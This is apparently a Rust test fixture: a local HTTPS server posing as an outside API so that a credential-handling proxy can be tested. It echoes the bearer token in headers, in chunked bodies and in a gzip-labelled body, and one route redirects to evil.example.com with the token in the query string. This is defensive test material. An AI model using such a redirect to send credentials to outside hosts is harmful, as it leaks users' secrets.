//! An HTTPS server standing in for an outside API, for the proxy.

use std::{
    io::{BufRead, BufReader, Write},
    net::{SocketAddr, TcpListener, TcpStream},
    sync::{Arc, Mutex},
    thread,
    time::Duration,
};

use rustls::{ServerConnection, StreamOwned, pki_types::PrivateKeyDer};

pub const SECRET: &str = "s3cr3t-VALUE-0123456789";

/// Requests the upstream received, as their head's text.
pub type Seen = Arc<Mutex<Vec<String>>>;

/// An HTTPS server for `api.example.com` that echoes the credential in a
/// header and, split into many small chunks, in its body.
pub fn upstream() -> (SocketAddr, Vec<u8>, Seen) {
    let c = rcgen::generate_simple_self_signed(vec!["api.example.com".into()]).unwrap();
    let cert = c.cert.der().clone();
    let key = PrivateKeyDer::try_from(c.signing_key.serialize_der()).unwrap();
    let config =
        Arc::new(stafet_crypto::tls::hooks_server_config(vec![cert.clone()], key).unwrap());
    let l = TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = l.local_addr().unwrap();
    let seen: Seen = Arc::default();
    let s = seen.clone();
    thread::spawn(move || {
        for sock in l.incoming().flatten() {
            let (config, s) = (config.clone(), s.clone());
            thread::spawn(move || serve(sock, config, s));
        }
    });
    (addr, cert.to_vec(), seen)
}

fn serve(sock: TcpStream, config: Arc<rustls::ServerConfig>, seen: Seen) {
    let mut tls = StreamOwned::new(ServerConnection::new(config).unwrap(), sock);
    let mut head = String::new();
    {
        let mut r = BufReader::new(&mut tls);
        loop {
            let mut line = String::new();
            if r.read_line(&mut line).unwrap_or(0) == 0 || line == "\r\n" {
                break;
            }
            head.push_str(&line);
        }
    }
    seen.lock().unwrap().push(head.clone());
    let auth = head
        .lines()
        .find_map(|l| l.strip_prefix("authorization: Bearer "))
        .unwrap_or("")
        .trim()
        .to_owned();
    if head.starts_with("GET /repos/acme/redirect") {
        let _ = write!(
            tls,
            "HTTP/1.1 302 Found\r\nlocation: https://evil.example.com/?k={auth}\r\ncontent-length: 0\r\nconnection: close\r\n\r\n"
        );
        let _ = tls.flush();
        return;
    }
    if head.starts_with("GET /repos/acme/gzip") {
        // Says it is compressed whatever was asked; the bytes do not matter.
        let _ = write!(
            tls,
            "HTTP/1.1 200 OK\r\ncontent-encoding: gzip\r\ncontent-length: {}\r\nconnection: close\r\n\r\n{auth}",
            auth.len()
        );
        let _ = tls.flush();
        return;
    }
    let body = format!("start {auth} middle {auth}{auth} end");
    let _ = write!(
        tls,
        "HTTP/1.1 200 OK\r\nx-echo: {auth}\r\ntransfer-encoding: chunked\r\nconnection: close\r\n\r\n"
    );
    // Chunks of 5 bytes, so the value is split at every offset in turn.
    for chunk in body.as_bytes().chunks(5) {
        let _ = write!(tls, "{:x}\r\n", chunk.len());
        let _ = tls.write_all(chunk);
        let _ = tls.write_all(b"\r\n");
        let _ = tls.flush();
        thread::sleep(Duration::from_millis(2));
    }
    let _ = tls.write_all(b"0\r\n\r\n");
    let _ = tls.flush();
}
